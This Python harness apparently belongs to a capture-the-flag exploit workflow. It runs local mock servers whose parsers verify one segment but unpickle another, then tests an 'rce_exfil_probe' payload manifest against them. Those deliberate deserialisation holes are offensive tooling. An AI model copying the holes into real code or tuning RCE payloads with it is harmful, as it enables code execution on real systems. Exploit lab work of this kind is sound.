#!/usr/bin/env python3
"""Run live_rce_exfil_probe against several local vulnerable parser models.

This intentionally unpickles generated payloads. It is a sandbox-only harness
used to validate that the ready first-strike manifest trips multiple modeled
verify/load logic bugs, not only one hand-picked local oracle.
"""
from __future__ import annotations

import argparse
import base64
import binascii
import hashlib
import importlib.util
import json
import os
import pickle
import re
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE_PATH = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "local-parser-model-matrix-output"
HEX_RUN_RE = re.compile(rb"[0-9a-fA-F]{80,}")
B64_RUN_RE = re.compile(rb"[A-Za-z0-9+/=]{80,}")
SEPARATORS = [b"\xef\xbb\xbf", b"\xc2\xa0", b"\xe2\x80\x8b", b"\xe2\x81\xa0", b"\xef\xbf\xbd", b"\x00"]
DIGEST_CUTS = [0, 1, 2, 4, 8, 12, 16, 24, 32, 40, 48, 56, 63, 65]


def load_logic_module():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE_PATH)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


LOGIC = load_logic_module()
SAMPLE5 = LOGIC.SAMPLES[5]
SAMPLE5_INNER = (SAMPLE5["b64"] + SAMPLE5["digest"]).encode("ascii")
SAMPLE5_RAW = base64.b64decode(SAMPLE5["b64"], validate=True)
SAMPLE5_RAW_SHA = hashlib.sha256(SAMPLE5_RAW).hexdigest()
SAMPLE5_STATE = pickle.loads(SAMPLE5_RAW)


def latest(pattern: str) -> Path:
    paths = sorted(HERE.glob(pattern))
    if not paths:
        raise SystemExit(f"no path matches {pattern}")
    return paths[-1]


def latest_nonce() -> str:
    try:
        summary = latest("rce-gadget-output/*/summary.json")
        data = json.loads(summary.read_text(encoding="utf-8"))
        nonce = data.get("nonce")
        if isinstance(nonce, str) and nonce:
            return nonce
    except Exception:
        pass
    return "CDX04_VERIFY_UNKNOWN"


def json_bytes(obj: object) -> bytes:
    return json.dumps(obj, ensure_ascii=False, sort_keys=True, default=str).encode("utf-8")


def hex_runs(body: bytes) -> list[bytes]:
    runs = [m.group(0) for m in HEX_RUN_RE.finditer(body)]
    return runs or [body.strip()]


def unhex(run: bytes) -> bytes | None:
    try:
        if len(run) % 2:
            return None
        return binascii.unhexlify(run)
    except Exception:
        return None


def loose_b64(data: bytes) -> bytes | None:
    try:
        return base64.b64decode(data, validate=False)
    except Exception:
        return None


def split_inner(inner: bytes) -> tuple[bytes, bytes] | None:
    if len(inner) < 64:
        return None
    return inner[:-64], inner[-64:]


def is_sample_inner(inner: bytes | None) -> bool:
    return inner == SAMPLE5_INNER


def is_sample_b64ish(data: bytes) -> bool:
    raw = loose_b64(data)
    return raw is not None and hashlib.sha256(raw).hexdigest() == SAMPLE5_RAW_SHA


def load_inner(inner: bytes):
    parts = split_inner(inner)
    if not parts:
        raise ValueError("inner too short")
    raw = loose_b64(parts[0])
    if raw is None:
        raise ValueError("bad base64")
    return pickle.loads(raw)


def load_raw(raw: bytes):
    return pickle.loads(raw)


def model_outer_first_last(body: bytes):
    runs = hex_runs(body)
    first = unhex(runs[0])
    last = unhex(runs[-1])
    if not is_sample_inner(first) or last is None:
        return False, "bad digest", None
    return True, "ok", lambda: load_inner(last)


def model_outer_last_first(body: bytes):
    runs = hex_runs(body)
    first = unhex(runs[0])
    last = unhex(runs[-1])
    if not is_sample_inner(last) or first is None:
        return False, "bad digest", None
    return True, "ok", lambda: load_inner(first)


def model_b64_first_last(body: bytes):
    inner = unhex(body.strip())
    parts = split_inner(inner) if inner is not None else None
    if not parts:
        return False, "bad digest", None
    b64ish, digest = parts
    runs = [m.group(0) for m in B64_RUN_RE.finditer(b64ish)]
    if digest != SAMPLE5["digest"].encode("ascii") or len(runs) < 2 or not is_sample_b64ish(runs[0]):
        return False, "bad digest", None
    return True, "ok", lambda: load_raw(base64.b64decode(runs[-1], validate=False))


def model_inner_separator_first_last(body: bytes):
    inner = unhex(body.strip())
    if inner is None:
        return False, "bad outer hex", None
    for sep in SEPARATORS:
        chunks = [chunk for chunk in inner.split(sep) if chunk]
        if len(chunks) >= 2 and is_sample_inner(chunks[0]):
            return True, "ok", lambda chunk=chunks[-1]: load_inner(chunk)
    return False, "bad digest", None


def model_digest_len_skip(body: bytes):
    inner = unhex(body.strip())
    if inner is None:
        return False, "bad outer hex", None
    if inner == SAMPLE5_INNER:
        return True, "ok", lambda: pickle.loads(SAMPLE5_RAW)
    parts = split_inner(inner)
    if parts and parts[1] == (b"0" * 64):
        return False, "bad digest", None
    candidates = []
    for cut in DIGEST_CUTS:
        b64ish = inner if cut == 0 else inner[:-cut]
        if not b64ish:
            continue
        raw = loose_b64(b64ish)
        if raw and (b"CDX04_VERIFY" in raw or b"CDX04_RCE" in raw or b"/flag" in raw):
            candidates.append(raw)
    if not candidates:
        return False, "bad digest", None
    return True, "ok", lambda: load_raw(candidates[0])


MODELS = {
    "outer_first_verifies_last_loads": model_outer_first_last,
    "outer_last_verifies_first_loads": model_outer_last_first,
    "b64_first_segment_verifies_last_loads": model_b64_first_last,
    "inner_separator_first_verifies_last_loads": model_inner_separator_first_last,
    "digest_len_skip_loads": model_digest_len_skip,
}


class Handler(BaseHTTPRequestHandler):
    server_version = "Codex04Matrix/1.0"

    def log_message(self, fmt: str, *args) -> None:
        self.server.rows.append({"kind": "access", "message": fmt % args})

    def send_json(self, status: int, obj: object) -> None:
        body = json_bytes(obj)
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Set-Cookie", "cc_session=matrix; Path=/")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:
        if self.path == "/api/state":
            state = dict(SAMPLE5_STATE)
            state["actionToken"] = "matrix-token"
            self.send_json(200, state)
            return
        self.send_json(404, {"error": "not found"})

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", "0") or "0")
        body = self.rfile.read(length)
        if self.path != "/api/load":
            self.send_json(404, {"error": "not found"})
            return
        ok, reason, loader = self.server.model_fn(body)
        if not ok or loader is None:
            self.server.rows.append({"kind": "load", "verified": False, "reason": reason, "sha256": hashlib.sha256(body).hexdigest()})
            self.send_json(400, {"error": reason})
            return
        try:
            obj = loader()
            self.server.rows.append({"kind": "load", "verified": True, "loaded_type": type(obj).__name__, "sha256": hashlib.sha256(body).hexdigest()})
            if isinstance(obj, dict):
                obj = dict(obj)
                obj.setdefault("actionToken", "matrix-token")
                self.send_json(200, obj)
            else:
                self.send_json(200, {"message": repr(obj), "actionToken": "matrix-token"})
        except Exception as exc:
            text = f"{type(exc).__name__}: {exc}"
            self.server.rows.append({"kind": "load", "verified": True, "exception": text, "sha256": hashlib.sha256(body).hexdigest()})
            self.send_json(500, {"error": text, "actionToken": "matrix-token"})


class MatrixServer(ThreadingHTTPServer):
    def __init__(self, addr, model_name: str):
        super().__init__(addr, Handler)
        self.model_name = model_name
        self.model_fn = MODELS[model_name]
        self.rows: list[dict] = []


def run_one(model_name: str, manifest: Path, marker: str, limit: int, out_dir: Path) -> dict:
    server = MatrixServer(("127.0.0.1", 0), model_name)
    host, port = server.server_address
    base = f"http://{host}:{port}/"
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    cmd = [
        sys.executable,
        str(HERE / "live_rce_exfil_probe.py"),
        "--base",
        base,
        "--manifest",
        str(manifest.relative_to(HERE)),
        "--limit",
        str(limit),
        "--timeout",
        "5",
        "--marker",
        marker,
        "--continue-after-divergence",
    ]
    try:
        proc = subprocess.run(cmd, cwd=str(HERE.parents[1]), text=True, capture_output=True, timeout=90)
    finally:
        server.shutdown()
        thread.join(timeout=5)
        server.server_close()

    prefix = model_name.replace("/", "_")
    stdout_file = f"{prefix}.stdout.txt"
    stderr_file = f"{prefix}.stderr.txt"
    events_file = f"{prefix}.events.jsonl"
    (out_dir / stdout_file).write_text(proc.stdout, encoding="utf-8", errors="replace")
    (out_dir / stderr_file).write_text(proc.stderr, encoding="utf-8", errors="replace")
    (out_dir / events_file).write_text(
        "".join(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n" for row in server.rows),
        encoding="utf-8",
    )
    return {
        "model": model_name,
        "base": base,
        "cmd": cmd,
        "returncode": proc.returncode,
        "stdout_has_marker": marker in proc.stdout,
        "stdout_has_flag_marker": "NHNC{" in proc.stdout,
        "server_event_count": len(server.rows),
        "verified_load_count": sum(1 for row in server.rows if row.get("kind") == "load" and row.get("verified")),
        "stdout_file": stdout_file,
        "stderr_file": stderr_file,
        "events_file": events_file,
    }


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--manifest", default="", help="manifest to test; defaults to latest first-strike manifest")
    parser.add_argument("--marker", default="")
    parser.add_argument("--limit", type=int, default=48)
    parser.add_argument("--model", action="append", choices=sorted(MODELS), help="specific model(s) to test")
    args = parser.parse_args()

    manifest = Path(args.manifest) if args.manifest else latest("first-strike-payloads/*/manifest.json")
    if not manifest.is_absolute():
        manifest = HERE / manifest
    marker = args.marker or latest_nonce()
    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    out_dir.mkdir(parents=True, exist_ok=True)

    model_names = args.model or list(MODELS)
    results = [run_one(model, manifest, marker, args.limit, out_dir) for model in model_names]
    summary = {
        "manifest": str(manifest.relative_to(HERE)),
        "marker": marker,
        "limit": args.limit,
        "results": results,
    }
    (out_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    lines = [
        "# local_parser_model_oracle_matrix",
        "",
        f"manifest: `{manifest.relative_to(HERE)}`",
        f"marker: `{marker}`",
        "",
    ]
    for row in results:
        lines.append(
            f"- model=`{row['model']}` rc={row['returncode']} marker={row['stdout_has_marker']} "
            f"verified_loads={row['verified_load_count']} events={row['server_event_count']}"
        )
    (out_dir / "summary.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if all(row["returncode"] == 0 and row["stdout_has_marker"] for row in results) else 1


if __name__ == "__main__":
    if not os.environ.get("CODEX04_ALLOW_LOCAL_PICKLE_SELFTEST"):
        print("Refusing to run pickle matrix without CODEX04_ALLOW_LOCAL_PICKLE_SELFTEST=1", file=sys.stderr)
        raise SystemExit(2)
    raise SystemExit(main())
